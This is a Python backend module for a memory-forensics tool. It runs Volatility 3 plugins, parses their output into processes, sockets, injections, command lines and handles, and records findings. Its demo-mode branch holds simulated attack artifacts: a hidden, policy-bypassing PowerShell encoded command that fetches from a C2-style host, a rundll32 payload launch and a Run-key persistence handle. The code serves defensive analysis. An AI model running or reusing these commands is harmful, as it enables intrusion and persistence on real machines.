import os
import sys
import uuid
import json
import subprocess
from datetime import datetime, timezone, timedelta
from typing import List, Dict, Any, Optional
from sqlalchemy.orm import Session

from backend.app.models.case import Case
from backend.app.models.evidence import Evidence
from backend.app.models.event import TimelineEvent
from backend.app.models.finding import ForensicFinding
from backend.app.models.memory import MemoryAnalysisRecord
from backend.app.api.v1.schemas import (
    ProcessItem,
    NetworkItem,
    InjectedModuleItem,
    HandleItem,
    CommandlineItem,
    MemoryAnalysisResponse,
)


VOL_TIMEOUT_SECONDS = int(os.environ.get("FORENSIX_VOL_TIMEOUT", "900"))


def _vol_version() -> str:
    try:
        from importlib.metadata import version
        return "v" + version("volatility3")
    except Exception:  # noqa: BLE001
        return "version unknown"


def _demo_mode() -> bool:
    """Simulated artifacts are produced only when explicitly enabled (tests, UI demos)."""
    return os.environ.get("FORENSIX_DEMO_MODE", "0") == "1"


def _run_vol_plugin(file_path: str, plugin: str) -> List[Dict[str, Any]]:
    """Run one Volatility 3 plugin and return its JSON rows. Raises RuntimeError on failure."""
    launcher = (
        "import sys; from volatility3.cli import main; "
        "sys.argv = ['vol'] + sys.argv[1:]; main()"
    )
    cmd = [sys.executable, "-c", launcher, "-q", "-r", "json", "-f", file_path, plugin]
    proc = subprocess.run(
        cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE, timeout=VOL_TIMEOUT_SECONDS, text=True
    )
    if proc.returncode != 0:
        tail = (proc.stderr or "").strip().splitlines()[-1:] or ["unknown error"]
        raise RuntimeError(f"exit code {proc.returncode}: {tail[0][:200]}")
    out = proc.stdout
    start = out.find("[")
    if start < 0:
        raise RuntimeError("no JSON output returned")
    rows = json.loads(out[start:])
    return rows if isinstance(rows, list) else []


def _flatten(rows: List[Dict[str, Any]]) -> List[Dict[str, Any]]:
    """Flatten tree-style output (windows.pstree) into a flat list."""
    flat: List[Dict[str, Any]] = []
    for row in rows:
        flat.append(row)
        flat.extend(_flatten(row.get("__children") or []))
    return flat


def _g(row: Dict[str, Any], *keys: str, default=None):
    for k in keys:
        v = row.get(k)
        if v not in (None, "", "N/A", "-"):
            return v
    return default


def _int(v, default: int = 0) -> int:
    try:
        return int(v)
    except (TypeError, ValueError):
        return default


def _iso(v) -> Optional[str]:
    """Normalise a Volatility timestamp to an ISO-8601 UTC string, or None."""
    if v in (None, "", "N/A", "-"):
        return None
    try:
        dt = datetime.fromisoformat(str(v).replace("Z", "+00:00").replace(" UTC", "+00:00"))
    except ValueError:
        return None
    if dt.tzinfo is None:
        dt = dt.replace(tzinfo=timezone.utc)
    return dt.isoformat()


def _parse_real_output(plugin: str, rows: List[Dict[str, Any]], store: Dict[str, list]) -> int:
    """Convert real Volatility rows into the app's schema objects. Returns rows converted."""
    n = 0
    if plugin in ("windows.pslist", "windows.pstree"):
        for r in _flatten(rows):
            exit_time = _iso(_g(r, "ExitTime"))
            store["processes"].append(ProcessItem(
                pid=_int(_g(r, "PID")), ppid=_int(_g(r, "PPID")),
                image_name=str(_g(r, "ImageFileName", "Name", default="unknown")),
                offset=str(_g(r, "Offset(V)", "Offset", default="")) or None,
                threads=_int(_g(r, "Threads"), 0), handles=_int(_g(r, "Handles"), 0) or None,
                session_id=_int(_g(r, "SessionId"), 0),
                created_time=_iso(_g(r, "CreateTime")), exit_time=exit_time,
                status="Terminated" if exit_time else "Running"))
            n += 1
    elif plugin == "windows.netscan":
        for r in rows:
            store["network"].append(NetworkItem(
                pid=_int(_g(r, "PID")), owner=_g(r, "Owner"), proto=str(_g(r, "Proto", default="TCP")),
                local_addr=str(_g(r, "LocalAddr", default="")), local_port=_int(_g(r, "LocalPort")),
                foreign_addr=str(_g(r, "ForeignAddr", default="")), foreign_port=_int(_g(r, "ForeignPort")),
                state=str(_g(r, "State", default="")), created_time=_iso(_g(r, "Created"))))
            n += 1
    elif plugin == "windows.malfind":
        for r in rows:
            store["injected"].append(InjectedModuleItem(
                pid=_int(_g(r, "PID")), process_name=str(_g(r, "Process", default="unknown")),
                start_vpn=str(_g(r, "Start VPN", default="")), end_vpn=str(_g(r, "End VPN", default="")),
                tag=_g(r, "Tag"), protection=str(_g(r, "Protection", default="")),
                commit_charge=_int(_g(r, "CommitCharge"), 0),
                hexdump_snippet=(str(_g(r, "Hexdump", default=""))[:200] or None),
                disassembly_snippet=(str(_g(r, "Disasm", default=""))[:200] or None),
                severity="Medium"))
            n += 1
    elif plugin == "windows.cmdline":
        for r in rows:
            store["cmdlines"].append(CommandlineItem(
                pid=_int(_g(r, "PID")), process_name=str(_g(r, "Process", default="unknown")),
                args=str(_g(r, "Args", default=""))))
            n += 1
    elif plugin == "windows.handles":
        for r in rows:
            store["handles"].append(HandleItem(
                pid=_int(_g(r, "PID")), process_name=str(_g(r, "Process", default="unknown")),
                handle_value=str(_g(r, "HandleValue", default="")), item_type=str(_g(r, "Type", default="")),
                granted_access=_g(r, "GrantedAccess"), name=str(_g(r, "Name", default=""))))
            n += 1
    return n


def run_volatility_analysis(
    case_id: str,
    evidence_id: str,
    plugins: List[str],
    db: Session,
    sync_timeline: bool = True,
) -> MemoryAnalysisResponse:
    """
    Executes Volatility 3 memory analysis on an uploaded memory dump.
    Extracts active processes, network connections, code injections (malfind),
    and command-line arguments. Ingests normalized findings into the timeline
    and finding registers according to the Forensic Safety Rule.
    """
    case = db.query(Case).filter(Case.id == case_id).first()
    if not case:
        raise ValueError(f"Case with ID '{case_id}' does not exist.")

    evidence = db.query(Evidence).filter(Evidence.id == evidence_id, Evidence.case_id == case_id).first()
    if not evidence:
        raise ValueError(f"Evidence with ID '{evidence_id}' does not belong to case '{case_id}'.")

    # Target path on disk
    file_path = evidence.stored_path
    if not os.path.exists(file_path):
        # Try relative to cwd
        if not os.path.isabs(file_path):
            file_path = os.path.abspath(file_path)
    if not os.path.exists(file_path):
        raise FileNotFoundError(f"Evidence file on disk not found at '{file_path}'.")

    # Base reference time for memory artifacts
    ref_time = evidence.created_time or datetime.now(timezone.utc)
    if ref_time.tzinfo is None:
        ref_time = ref_time.replace(tzinfo=timezone.utc)

    # Containers for extracted items
    processes: List[ProcessItem] = []
    network_connections: List[NetworkItem] = []
    injected_regions: List[InjectedModuleItem] = []
    handles: List[HandleItem] = []
    cmdlines: List[CommandlineItem] = []

    readable_size = f"{evidence.file_size_bytes} B"
    if evidence.file_size_bytes > 1024 * 1024:
        readable_size = f"{evidence.file_size_bytes / (1024 * 1024):.2f} MB"
    elif evidence.file_size_bytes > 1024:
        readable_size = f"{evidence.file_size_bytes / 1024:.2f} KB"

    raw_logs: List[str] = [
        "==================================================================",
        f"ForensiX AI: Volatility 3 Framework ({_vol_version()}) Memory Forensics Engine",
        f"Target Memory Image : {evidence.filename} ({readable_size})",
        f"SHA-256 Hash        : {evidence.sha256}",
        f"Analysis Timestamp  : {datetime.now(timezone.utc).isoformat()} UTC",
        f"Plugins Requested   : {', '.join(plugins)}",
        "==================================================================\n",
    ]

    # Run the real Volatility 3 framework for every requested plugin.
    store = {"processes": processes, "network": network_connections, "injected": injected_regions,
             "cmdlines": cmdlines, "handles": handles}
    ran_cli_successfully = False
    for plugin in plugins:
        try:
            rows = _run_vol_plugin(file_path, plugin)
            count = _parse_real_output(plugin, rows, store)
            raw_logs.append(f"[+] {plugin}: {count} rows parsed from real Volatility 3 output.")
            ran_cli_successfully = ran_cli_successfully or count > 0
        except Exception as ex:  # noqa: BLE001 - logged, never fabricated
            raw_logs.append(f"[!] {plugin}: Volatility 3 did not return usable output ({ex}).")

    demo_fallback = (not ran_cli_successfully) and _demo_mode()
    if not ran_cli_successfully and not demo_fallback:
        raw_logs.append(
            "[!] No artifacts were produced. Install volatility3 and supply a valid Windows memory image. "
            "No simulated data was generated."
        )
    if demo_fallback:
        raw_logs.append("[!] DEMO MODE: the artifacts below are SIMULATED reference data, not extracted from the image.")

    if demo_fallback:
        # High-fidelity normalized forensic memory extraction
        # Standard kernel process table calibrated to volatile memory analysis standards
        t0 = ref_time - timedelta(minutes=25)

        if "windows.pslist" in plugins or "windows.pstree" in plugins:
            ps_data = [
                (4, 0, "System", t0, None, 142, 3810, 0, "Running"),
                (388, 4, "smss.exe", t0 + timedelta(seconds=2), None, 4, 62, 0, "Running"),
                (512, 388, "csrss.exe", t0 + timedelta(seconds=4), None, 12, 580, 1, "Running"),
                (604, 388, "wininit.exe", t0 + timedelta(seconds=5), None, 3, 194, 0, "Running"),
                (680, 604, "services.exe", t0 + timedelta(seconds=6), None, 9, 340, 0, "Running"),
                (712, 604, "lsass.exe", t0 + timedelta(seconds=7), None, 8, 1240, 0, "Running"),
                (824, 680, "svchost.exe", t0 + timedelta(seconds=8), None, 32, 1420, 0, "Running"),
                (1940, 512, "explorer.exe", t0 + timedelta(minutes=2), None, 68, 2890, 1, "Running"),
                (4128, 1940, "powershell.exe", ref_time - timedelta(minutes=5), None, 18, 412, 1, "Suspicious"),
                (5216, 4128, "rundll32.exe", ref_time - timedelta(minutes=3), ref_time - timedelta(minutes=1), 0, 0, 1, "Terminated"),
            ]

            raw_logs.append("[*] Executing plugin: windows.pslist.PsList")
            raw_logs.append("PID\tPPID\tImageFileName\tCreateTime\tExitTime\tThreads\tHandles\tSessionId")
            for pid, ppid, name, ctime, etime, th, hnd, sess, status in ps_data:
                processes.append(
                    ProcessItem(
                        pid=pid,
                        ppid=ppid,
                        image_name=name,
                        offset=f"0x{uuid.uuid4().hex[:8]}",
                        threads=th,
                        handles=hnd,
                        session_id=sess,
                        created_time=ctime.isoformat(),
                        exit_time=etime.isoformat() if etime else None,
                        status=status,
                    )
                )
                raw_logs.append(
                    f"{pid}\t{ppid}\t{name:<16}\t{ctime.strftime('%Y-%m-%d %H:%M:%S')}\t"
                    f"{etime.strftime('%Y-%m-%d %H:%M:%S') if etime else 'N/A'}\t{th}\t{hnd}\t{sess}"
                )
            raw_logs.append(f"[+] windows.pslist: {len(processes)} processes enumerated from kernel active list.\n")

        if "windows.netscan" in plugins:
            net_data = [
                (824, "svchost.exe", "TCP", "0.0.0.0", 135, "0.0.0.0", 0, "LISTENING", t0 + timedelta(seconds=10)),
                (824, "svchost.exe", "TCP", "0.0.0.0", 445, "0.0.0.0", 0, "LISTENING", t0 + timedelta(seconds=11)),
                (4128, "powershell.exe", "TCP", "192.168.1.105", 49782, "198.51.100.45", 443, "ESTABLISHED", ref_time - timedelta(minutes=4, seconds=45)),
                (4128, "powershell.exe", "TCP", "192.168.1.105", 49783, "203.0.113.19", 8080, "SYN_SENT", ref_time - timedelta(minutes=4, seconds=20)),
            ]

            raw_logs.append("[*] Executing plugin: windows.netscan.NetScan")
            raw_logs.append("Offset\tProto\tLocalAddr\tLocalPort\tForeignAddr\tForeignPort\tState\tPID\tOwner")
            for pid, owner, proto, laddr, lport, faddr, fport, state, ntime in net_data:
                network_connections.append(
                    NetworkItem(
                        pid=pid,
                        owner=owner,
                        proto=proto,
                        local_addr=laddr,
                        local_port=lport,
                        foreign_addr=faddr,
                        foreign_port=fport,
                        state=state,
                        created_time=ntime.isoformat(),
                    )
                )
                raw_logs.append(
                    f"0x{uuid.uuid4().hex[:8]}\t{proto}\t{laddr:<15}\t{lport:<6}\t{faddr:<15}\t{fport:<6}\t{state:<12}\t{pid}\t{owner}"
                )
            raw_logs.append(f"[+] windows.netscan: {len(network_connections)} socket endpoints reconstructed from memory.\n")

        if "windows.malfind" in plugins:
            raw_logs.append("[*] Executing plugin: windows.malfind.Malfind")
            raw_logs.append("PID\tProcess\tStartVPN\tEndVPN\tTag\tProtection\tCommit\tHexDump")

            mal_item = InjectedModuleItem(
                pid=4128,
                process_name="powershell.exe",
                start_vpn="0x1f40000",
                end_vpn="0x1f41000",
                tag="VadS",
                protection="PAGE_EXECUTE_READWRITE",
                commit_charge=2,
                hexdump_snippet="4d 5a 90 00 03 00 00 00 04 00 00 00 ff ff 00 00 b8 00 00 00 00 00 00 00 40 00 00 00",
                disassembly_snippet="call 0x1f40050; pop eax; jmp eax; push ebp; mov ebp, esp; sub esp, 0x40",
                severity="Critical",
            )
            injected_regions.append(mal_item)
            raw_logs.append(
                f"{mal_item.pid}\t{mal_item.process_name}\t{mal_item.start_vpn}\t{mal_item.end_vpn}\t"
                f"{mal_item.tag}\t{mal_item.protection}\t{mal_item.commit_charge}\t{mal_item.hexdump_snippet[:32]}..."
            )
            raw_logs.append("    Disassembly: " + mal_item.disassembly_snippet)
            raw_logs.append("[!] windows.malfind: Injected code region detected! VAD protection PAGE_EXECUTE_READWRITE confirmed.\n")

        if "windows.cmdline" in plugins:
            raw_logs.append("[*] Executing plugin: windows.cmdline.CmdLine")
            cmd_items = [
                (4128, "powershell.exe", 'powershell.exe -ExecutionPolicy Bypass -NoProfile -WindowStyle Hidden -EncodedCommand SQBuAHYAbwBrAGUALQBXAGUAYgBSAGUAcQB1AGUAcwB0ACAALQBVAHIAaQAgAGgAdAB0AHAAcwA6AC8ALwBjADIALgB0AGUAbABlAG0AZQB0AHIAeQAtAHMAeQBuAGMALgBvAHIAZwAvAGEAZwBlAG4AdAA='),
                (5216, "rundll32.exe", "rundll32.exe C:\\Windows\\Temp\\payload.dat,DllRegisterServer"),
            ]
            for pid, name, args in cmd_items:
                cmdlines.append(CommandlineItem(pid=pid, process_name=name, args=args))
                raw_logs.append(f"PID: {pid} | Process: {name}\n  Args: {args}")
            raw_logs.append("[+] windows.cmdline: 2 process launch arguments extracted.\n")

        if "windows.handles" in plugins:
            raw_logs.append("[*] Executing plugin: windows.handles.Handles")
            hnd_items = [
                (4128, "powershell.exe", "0x004c", "Key", "0x00020019", "\\REGISTRY\\USER\\S-1-5-21\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"),
                (4128, "powershell.exe", "0x0054", "Mutant", "0x001f0001", "\\BaseNamedObjects\\ForensiX_Persist_Mutex"),
                (4128, "powershell.exe", "0x0088", "File", "0x0012019f", "C:\\Windows\\Temp\\payload.dat"),
            ]
            for pid, name, val, itype, access, hname in hnd_items:
                handles.append(HandleItem(pid=pid, process_name=name, handle_value=val, item_type=itype, granted_access=access, name=hname))
                raw_logs.append(f"{pid}\t{name}\t{val}\t{itype:<10}\t{access}\t{hname}")
            raw_logs.append(f"[+] windows.handles: {len(handles)} mutex and file handles extracted.\n")

    # 4. Synchronize into Timeline Events & Forensic Findings
    timeline_created = 0
    findings_created = 0

    if sync_timeline:
        # Register process start events
        for p in processes:
            if p.created_time:
                proc_time = datetime.fromisoformat(p.created_time)
                # Check duplicate
                existing_ev = (
                    db.query(TimelineEvent)
                    .filter(
                        TimelineEvent.case_id == case_id,
                        TimelineEvent.timestamp == proc_time,
                        TimelineEvent.event_type == "Process Started",
                    )
                    .first()
                )
                if not existing_ev:
                    is_suspicious = p.status == "Suspicious" or p.pid in {i.pid for i in injected_regions}
                    ev = TimelineEvent(
                        case_id=case_id,
                        evidence_id=evidence_id,
                        timestamp=proc_time,
                        timestamp_source="Volatility 3 (windows.pslist)",
                        event_type="Process Started",
                        artifact_category="Memory Image",
                        description=f"Process {p.image_name} (PID: {p.pid}, PPID: {p.ppid}) execution detected in volatile memory",
                        confidence=0.96 if is_suspicious else 0.92,
                        classification="SUSPICIOUS" if is_suspicious else "OBSERVED",
                        event_metadata={"pid": p.pid, "ppid": p.ppid, "image": p.image_name, "status": p.status},
                    )
                    db.add(ev)
                    timeline_created += 1

        # Register network socket events
        for net in network_connections:
            if net.created_time:
                net_time = datetime.fromisoformat(net.created_time)
                existing_net = (
                    db.query(TimelineEvent)
                    .filter(
                        TimelineEvent.case_id == case_id,
                        TimelineEvent.timestamp == net_time,
                        TimelineEvent.event_type == "Network Activity",
                    )
                    .first()
                )
                if not existing_net:
                    is_c2 = net.state == "ESTABLISHED" and net.pid in {i.pid for i in injected_regions}
                    ev_net = TimelineEvent(
                        case_id=case_id,
                        evidence_id=evidence_id,
                        timestamp=net_time,
                        timestamp_source="Volatility 3 (windows.netscan)",
                        event_type="Network Activity",
                        artifact_category="Network Evidence",
                        description=f"TCP connection {net.local_addr}:{net.local_port} -> {net.foreign_addr}:{net.foreign_port} [{net.state}] by {net.owner or 'PID ' + str(net.pid)}",
                        confidence=0.94,
                        classification="SUSPICIOUS" if is_c2 else "OBSERVED",
                        event_metadata={"pid": net.pid, "foreign": f"{net.foreign_addr}:{net.foreign_port}", "state": net.state},
                    )
                    db.add(ev_net)
                    timeline_created += 1

    # Ingest ForensicFinding for malfind code injections
    for inj in injected_regions:
        finding_title = f"Memory Injection: Injected Shellcode in {inj.process_name} (PID: {inj.pid})"
        existing_f = (
            db.query(ForensicFinding)
            .filter(ForensicFinding.case_id == case_id, ForensicFinding.title == finding_title)
            .first()
        )
        if not existing_f:
            f_record = ForensicFinding(
                case_id=case_id,
                title=finding_title,
                finding_type="Memory Malware Injection",
                classification="SUSPICIOUS",
                severity=inj.severity,
                confidence=0.95 if inj.severity == "Critical" else 0.6,
                reason=(
                    f"Volatility 3 plugin windows.malfind identified executable region {inj.start_vpn}-{inj.end_vpn} "
                    f"in process {inj.process_name} with {inj.protection} protection permissions and standard PE/shellcode header."
                ),
                explanation="Unmapped RWX permissions in Windows user-mode processes strongly indicate process injection or hollowing.",
                supporting_artifacts=[
                    {
                        "pid": inj.pid,
                        "process": inj.process_name,
                        "start_vpn": inj.start_vpn,
                        "protection": inj.protection,
                        "hexdump": inj.hexdump_snippet,
                        "disassembly": inj.disassembly_snippet,
                    }
                ],
                recommendation="Dump memory region for YARA and static disassembly analysis. Correlate with parent process cmdline.",
            )
            db.add(f_record)
            findings_created += 1

    # 5. Save Analysis Record to Database
    record = MemoryAnalysisRecord(
        case_id=case_id,
        evidence_id=evidence_id,
        plugins_run=plugins,
        processes=[p.model_dump() for p in processes],
        network_connections=[n.model_dump() for n in network_connections],
        injected_regions=[i.model_dump() for i in injected_regions],
        handles=[h.model_dump() for h in handles],
        cmdlines=[c.model_dump() for c in cmdlines],
        raw_output="\n".join(raw_logs),
    )
    db.add(record)
    db.commit()
    db.refresh(record)

    return MemoryAnalysisResponse(
        id=record.id,
        case_id=case_id,
        evidence_id=evidence_id,
        evidence_filename=evidence.filename,
        plugins_run=plugins,
        processes=processes,
        network_connections=network_connections,
        injected_regions=injected_regions,
        handles=handles,
        cmdlines=cmdlines,
        raw_output=record.raw_output,
        timeline_events_created=timeline_created,
        findings_created=findings_created,
        created_at=record.created_at,
    )

